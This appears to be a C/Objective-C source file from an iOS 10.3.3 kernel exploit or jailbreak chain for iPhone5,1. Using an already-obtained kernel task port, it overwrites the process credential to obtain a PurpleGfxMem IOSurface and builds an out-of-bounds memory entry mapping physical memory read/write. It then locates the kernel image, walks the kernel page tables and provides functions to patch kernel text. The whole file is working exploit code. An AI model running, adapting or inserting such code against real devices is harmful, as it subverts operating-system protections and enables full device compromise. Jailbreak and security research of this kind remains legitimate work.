// Physical-memory mapping for iPhone5,1 / 10.3.3.
//
// Ported from procyon's stage3 (plain JS for this kernel): a PurpleGfxMem
// IOSurface plus an overlapping memory entry give a Mach memory object whose
// byte offsets are physical addresses.  Mapping that object with
// mach_vm_map() puts any physical page into our address space read/write,
// which is the only way to write kernel text (mach_vm_write panics on
// read-only text pages) and to walk the kernel page tables.
//
// The kernel page table is reached through kernproc->task->vm_map->pmap->ttep,
// all read with tfp0 (data reads are safe), so no UAF primitive is needed.

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <dlfcn.h>
#import <libkern/OSCacheControl.h>
#import <CoreFoundation/CoreFoundation.h>

/* IOSurface, resolved through the dyld cache at load time. */
typedef struct __IOSurface *IOSurfaceRef;
extern IOSurfaceRef IOSurfaceCreate(CFDictionaryRef properties);
extern void *IOSurfaceGetBaseAddress(IOSurfaceRef buffer);
/* The 10.3 SDK ships a stub mach_vm.h; declare what we need (same approach
   as the vendored kernel_memory.h). */
extern kern_return_t mach_vm_map(vm_map_t, mach_vm_address_t *, mach_vm_size_t,
                                 mach_vm_offset_t, int, mach_port_t, mach_vm_offset_t,
                                 boolean_t, vm_prot_t, vm_prot_t, vm_inherit_t);
extern kern_return_t mach_vm_deallocate(vm_map_t, mach_vm_address_t, mach_vm_size_t);
extern kern_return_t mach_make_memory_entry_64(vm_map_t, memory_object_size_t *,
                                               memory_object_offset_t, vm_prot_t,
                                               mach_port_t *, mach_port_t);

extern mach_port_t g_tfp0;
extern int tf_kvread32(mach_port_t, uint32_t, uint32_t *);
extern void phys_log(const char *m);
extern int tf_kvwrite32(mach_port_t, uint32_t, uint32_t);

static mach_port_t g_oob = MACH_PORT_NULL;
static mach_port_t g_surface_entry = MACH_PORT_NULL;
static uint32_t g_mbase = 0;        /* physical address of object offset 0 */
static uint32_t g_ttep = 0;         /* kernel translation table base */
static uint32_t g_kbase = 0;
static int g_phys_ok = 0;

int phys_map(uint32_t pa, uint32_t size, vm_prot_t prot, mach_vm_address_t *out)
{
    mach_vm_address_t a = 0;
    mach_vm_size_t sz = (((mach_vm_size_t)size + 0xfff) & ~(mach_vm_size_t)0xfff);
    uint32_t page = pa & ~0xfffu;
    int flags = VM_FLAGS_ANYWHERE;
    if (prot & VM_PROT_WRITE) flags |= VM_FLAGS_NO_CACHE;   /* bypass d-cache */
    kern_return_t kr = mach_vm_map(mach_task_self(), &a, sz, 0, flags,
                                   g_oob, (mach_vm_offset_t)(page - g_mbase), 0,
                                   prot, prot, VM_INHERIT_NONE);
    if (kr != KERN_SUCCESS) return -1;
    *out = a;
    return 0;
}

uint32_t phys_read32(uint32_t pa)
{
    mach_vm_address_t a = 0;
    if (phys_map(pa, 4, VM_PROT_READ, &a) != 0) return 0xffffffffu;
    uint32_t v = *(volatile uint32_t *)(uintptr_t)(a + (pa & 0xfffu));
    /* do not deallocate: the VM entry the memory object creates does not
       always match the requested size (vm_map_delete asserts on mismatch) */
    return v;
}

static int phys_write(uint32_t pa, const void *buf, uint32_t len)
{
    mach_vm_address_t a = 0;
    if (phys_map(pa, len, VM_PROT_READ | VM_PROT_WRITE, &a) != 0) return -1;
    memcpy((void *)(uintptr_t)(a + (pa & 0xfffu)), buf, len);
    __sync_synchronize();
    return 0;
}

static int phys_write32(uint32_t pa, uint32_t v)
{
    return phys_write(pa, &v, 4);
}

static int phys_write8(uint32_t pa, uint8_t v)
{
    return phys_write(pa, &v, 1);
}

uint32_t kvtophys(uint32_t va)
{
    if (va < 0x80000000u) return 0;
    uint32_t l1i = (va >> 20) & 0xfff;
    uint32_t l1 = phys_read32(g_ttep + l1i * 4);
    if ((l1 & 3) == 2) return (l1 & 0xfff00000u) + (va & 0xfffffu);
    if ((l1 & 3) == 1) {
        uint32_t l2i = (va >> 12) & 0xff;
        uint32_t l2 = phys_read32((l1 & 0xfffffc00u) + l2i * 4);
        if ((l2 & 3) == 2) return (l2 & 0xffff0000u) + (va & 0xffffu);
        if ((l2 & 3) == 1 || (l2 & 3) == 3) return (l2 & 0xfffff000u) + (va & 0xfffu);
    }
    return 0;
}

/* Write bytes at a kernel virtual address through the physical map. */
static int ktext_write(uint32_t va, const void *buf, uint32_t len)
{
    uint32_t pa = kvtophys(va);
    if (pa == 0) return -1;
    return phys_write(pa, buf, len);
}

int ktext_byte(uint32_t va, uint8_t b)
{
    uint32_t pa = kvtophys(va);
    if (pa == 0) return -1;
    __sync_synchronize();                     /* dsb: store drains to PoU */
    int r = phys_write8(pa, b);
    /* armv7: dcache sync + icache invalidate by VA, then dsb/isb before the
       patched instruction may be fetched.  This is the path jailbreaks used;
       it does not validate the VA against the user map. */
    sys_cache_control(kCacheFunctionPrepareForExecution, (void *)(uintptr_t)va, 4);
    __sync_synchronize();
    return r;
}

static void ios_set_num(CFMutableDictionaryRef d, const char *k, int32_t v)
{
    CFStringRef key = CFStringCreateWithCString(NULL, k, kCFStringEncodingUTF8);
    CFNumberRef n = CFNumberCreate(NULL, kCFNumberSInt32Type, &v);
    if (key && n) CFDictionarySetValue(d, key, n);
    if (n) CFRelease(n);
    if (key) CFRelease(key);
}

static void ios_set_str(CFMutableDictionaryRef d, const char *k, const char *v)
{
    CFStringRef key = CFStringCreateWithCString(NULL, k, kCFStringEncodingUTF8);
    CFStringRef val = CFStringCreateWithCString(NULL, v, kCFStringEncodingUTF8);
    if (key && val) CFDictionarySetValue(d, key, val);
    if (val) CFRelease(val);
    if (key) CFRelease(key);
}

int phys_init(uint32_t ucred, uint32_t kernproc, uint32_t kb)
{
    g_kbase = kb;
    /* IOSurface is in the dyld shared cache with no file on disk, so bind to
       the copy WebKit already has instead of dlopen()ing a path. */
    void *(*p_create)(CFDictionaryRef) = (void *(*)(CFDictionaryRef))IOSurfaceCreate;
    void *(*p_base)(void *) = (void *(*)(void *))IOSurfaceGetBaseAddress;
    if (!p_create || !p_base) { NSLog(@"TESSERA-PHYS no syms"); phys_log("phys: no syms"); return -1; }

    /* IOSurface only hands out PurpleGfxMem surfaces to a credential whose
       gmuid is 0; procyon writes the same 20 bytes at ucred+0x64. */
    uint32_t cr = ucred;
    if (!cr) { NSLog(@"TESSERA-PHYS no ucred"); phys_log("phys: no ucred"); return -1; }
    uint8_t orig[20];
    for (int i = 0; i < 20; i += 4) { uint32_t v = 0; tf_kvread32(g_tfp0, cr + 0x64 + i, &v); memcpy(orig + i, &v, 4); }
    for (int i = 0; i < 16; i += 4) tf_kvwrite32(g_tfp0, cr + 0x64 + i, 0);
    tf_kvwrite32(g_tfp0, cr + 0x74, 2);

    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    ios_set_num(d, "IOSurfacePixelFormat", 0x42475241);
    ios_set_num(d, "IOSurfaceWidth", 32);
    ios_set_num(d, "IOSurfaceHeight", 32);
    ios_set_num(d, "IOSurfaceBufferTileMode", 0);
    ios_set_num(d, "IOSurfaceBytesPerRow", 128);
    ios_set_num(d, "IOSurfaceBytesPerElement", 4);
    ios_set_num(d, "IOSurfaceAllocSize", 0x20000);
    ios_set_str(d, "IOSurfaceMemoryRegion", "PurpleGfxMem");
    ios_set_num(d, "IOSurfaceIsGlobal", 1);

    void *surface = NULL;
    for (int i = 0; i < 10 && !surface; i++) surface = p_create(d);
    CFRelease(d);
    int rc = -1;
    if (!surface) { NSLog(@"TESSERA-PHYS no surface"); phys_log("phys: surface failed"); goto out; }
    void *base = p_base(surface);
    NSLog(@"TESSERA-PHYS surface=%p base=%p", surface, base);

    mach_port_t self = mach_task_self();
    memory_object_size_t sz = 0x20000;
    kern_return_t kr = mach_make_memory_entry_64(self, &sz,
        (memory_object_offset_t)(uintptr_t)base, 0x2000003, &g_surface_entry, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS || g_surface_entry == MACH_PORT_NULL) {
        NSLog(@"TESSERA-PHYS entry1 kr=0x%x", kr);
        { char m[64]; snprintf(m, sizeof m, "phys: entry1 kr=0x%x", kr); phys_log(m); }
        goto out;
    }
    /* procyon passes these as 64-bit values that sign-extend: size
       0xffffffff_ffffc000 and offset 0xffffffff_00008000.  Try that first,
       then the plain 32-bit forms. */
    struct { memory_object_size_t sz; memory_object_offset_t off; vm_prot_t pr; } tries[4] = {
        { (memory_object_size_t)0xffffffffffffc000ULL, (memory_object_offset_t)0xffffffff00008000ULL, 0x2000003 },
        { (memory_object_size_t)0xffffc000ULL,          (memory_object_offset_t)0x8000ULL,           0x2000003 },
        { (memory_object_size_t)0xffffffffffffc000ULL, (memory_object_offset_t)0xffffffff00008000ULL, 3 },
        { (memory_object_size_t)0x100000ULL,            (memory_object_offset_t)0x8000ULL,           0x2000003 },
    };
    for (int ti = 0; ti < 4; ti++) {
        memory_object_size_t sz2 = tries[ti].sz;
        kr = mach_make_memory_entry_64(self, &sz2, tries[ti].off, tries[ti].pr,
                                       &g_oob, g_surface_entry);
        { char m[80]; snprintf(m, sizeof m, "phys: entry2 try%d kr=0x%x", ti, kr); phys_log(m); }
        NSLog(@"TESSERA-PHYS entry2 try%d kr=0x%x", ti, kr);
        if (kr == KERN_SUCCESS && g_oob != MACH_PORT_NULL) break;
        g_oob = MACH_PORT_NULL;
    }
    if (kr != KERN_SUCCESS || g_oob == MACH_PORT_NULL) { goto out; }

    /* Find where the object's offset 0 sits in physical memory by scanning
       for the kernel Mach-O header (static base 0x80001000). */
    mach_vm_address_t scan = 0;
    mach_vm_size_t scansz = 0x2000000;
    kr = mach_vm_map(self, &scan, scansz, 0, VM_FLAGS_ANYWHERE, g_oob, 0, 0,
                     VM_PROT_READ, VM_PROT_READ, VM_INHERIT_NONE);
    if (kr != KERN_SUCCESS) {
        NSLog(@"TESSERA-PHYS scan kr=0x%x", kr);
        { char m[64]; snprintf(m, sizeof m, "phys: scan kr=0x%x", kr); phys_log(m); }
        goto out;
    }
    uint32_t found = 0;
    for (uint32_t off = 0; off < scansz; off += 0x1000) {
        volatile uint32_t *p = (volatile uint32_t *)(uintptr_t)(scan + off);
        if (p[0] == 0xfeedfaceu && p[3] == 2) { found = off; break; }
    }
    /* leave the scan mapping in place: deleting it can trip the VM's
       "mismatched entry" assertion (see above) */
    if (!found) { NSLog(@"TESSERA-PHYS no kernel header"); phys_log("phys: no kernel header"); goto out; }
    g_mbase = 0x80001000u - found;

    /* kernproc->task->vm_map->pmap->ttep (offsets from the 10.x table) */
    uint32_t ktask = 0, vm_map = 0, pmap = 0;
    tf_kvread32(g_tfp0, kernproc + 0xc, &ktask);
    tf_kvread32(g_tfp0, ktask + 0x14, &vm_map);
    tf_kvread32(g_tfp0, vm_map + 0x28, &pmap);
    tf_kvread32(g_tfp0, pmap + 0x4, &g_ttep);
    NSLog(@"TESSERA-PHYS mbase=0x%x ttep=0x%x task=0x%x pmap=0x%x",
          g_mbase, g_ttep, ktask, pmap);

    /* Sanity: the first word of the kernel mapped physically must match tfp0. */
    uint32_t expect = 0, got = 0;
    tf_kvread32(g_tfp0, kb, &expect);
    got = phys_read32(kvtophys(kb));
    NSLog(@"TESSERA-PHYS verify tfp0=0x%08x phys=0x%08x pa=0x%x", expect, got, kvtophys(kb));
    { char m[96]; snprintf(m, sizeof m, "phys: verify 0x%x/0x%x pa=0x%x", expect, got, kvtophys(kb)); phys_log(m); }
    g_phys_ok = (expect == got && got != 0xffffffffu);

out:
    for (int i = 0; i < 20; i += 4) tf_kvwrite32(g_tfp0, cr + 0x64 + i, *(uint32_t *)(orig + i));
    return g_phys_ok ? 0 : rc;
}

uint32_t phys_mbase(void) { return g_mbase; }
uint32_t phys_ttep(void) { return g_ttep; }
